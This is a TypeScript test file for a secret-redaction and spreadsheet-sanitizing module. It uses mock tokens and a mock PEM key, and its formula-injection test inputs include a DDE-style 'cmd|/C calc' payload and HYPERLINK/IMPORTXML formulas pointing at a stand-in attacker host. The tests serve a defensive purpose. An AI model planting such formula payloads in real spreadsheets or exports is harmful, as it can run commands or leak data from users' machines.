import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import { neutralizeSheetFormula, sanitizeCloudPayload } from './cloud-sanitizer'

describe('cloud-sanitizer (DO-028)', () => {
  it('redacts Bearer tokens, PATs, runtime secrets, emails, paths, Google OAuth tokens, and blockedPatterns', () => {
    const input = {
      notes: [
        'Authorization: Bearer super_secret_bearer_token_123456',
        'Reporter: dev@example.org at C:\\Users\\alice\\app\\log.txt',
        'Tokens: ghp_1234567890abcdef1234567890 and ya29.a0AfH6SMBxMockGoogleAccess999',
        'Runtime PAT: my_custom_jira_pat_998877 and PROJECT_CODENAME_X',
      ].join('\n'),
    }

    const res = sanitizeCloudPayload(input, {
      runtimeSecrets: ['my_custom_jira_pat_998877'],
      blockedPatterns: ['PROJECT_CODENAME_X'],
      strictBlockOnResidualSecret: true,
    })

    assert.equal(res.blocked, false)
    assert.ok(res.redactedCount >= 6)
    assert.equal(res.sanitized.notes.includes('super_secret_bearer_token_123456'), false)
    assert.equal(res.sanitized.notes.includes('ghp_1234567890abcdef1234567890'), false)
    assert.equal(res.sanitized.notes.includes('ya29.a0AfH6SMBxMockGoogleAccess999'), false)
    assert.equal(res.sanitized.notes.includes('my_custom_jira_pat_998877'), false)
    assert.equal(res.sanitized.notes.includes('dev@example.org'), false)
    assert.equal(res.sanitized.notes.includes('C:\\Users\\alice'), false)
    assert.equal(res.sanitized.notes.includes('PROJECT_CODENAME_X'), false)
  })

  it('neutralizes Google Sheets Formula Injection prefixes (=, +, -, @) while keeping negative numbers intact', () => {
    assert.equal(neutralizeSheetFormula('=SUM(A1:A10)'), "'=SUM(A1:A10)")
    assert.equal(neutralizeSheetFormula('+1+1'), "'+1+1")
    assert.equal(neutralizeSheetFormula("-cmd|'/C calc'!A0"), "'-cmd|'/C calc'!A0")
    assert.equal(
      neutralizeSheetFormula('@HYPERLINK("https://evil.example.com")'),
      '\'@HYPERLINK("https://evil.example.com")',
    )
    assert.equal(
      neutralizeSheetFormula('  =IMPORTXML("https://evil.example.com")'),
      '\'  =IMPORTXML("https://evil.example.com")',
    )
    assert.equal(neutralizeSheetFormula('-42.5'), '-42.5')
    assert.equal(neutralizeSheetFormula('Ready'), 'Ready')

    const cells = sanitizeCloudPayload(['=SUM(1,2)', '+cmd', '-run', '@link'], {
      runtimeSecrets: [],
      sheetCells: true,
    })
    assert.deepEqual(cells.sanitized, ["'=SUM(1,2)", "'+cmd", "'-run", "'@link"])
  })

  it('enforces strictBlockOnResidualSecret when a critical PEM Private Key block is present', () => {
    const pemPayload = {
      note: 'Key dump:\n-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA0123456789\n-----END RSA PRIVATE KEY-----',
    }
    const strictRes = sanitizeCloudPayload(pemPayload, {
      runtimeSecrets: [],
      strictBlockOnResidualSecret: true,
    })
    assert.equal(strictRes.blocked, true)
    assert.ok(strictRes.residualSecrets.length >= 1)
    assert.equal(strictRes.sanitized.note.includes('MIIEpAIBAAKCAQEA0123456789'), false)

    const nonStrictRes = sanitizeCloudPayload(pemPayload, {
      runtimeSecrets: [],
      strictBlockOnResidualSecret: false,
    })
    assert.equal(nonStrictRes.blocked, false)
    assert.ok(nonStrictRes.residualSecrets.length >= 1)
    assert.equal(nonStrictRes.sanitized.note.includes('MIIEpAIBAAKCAQEA0123456789'), false)
  })
})
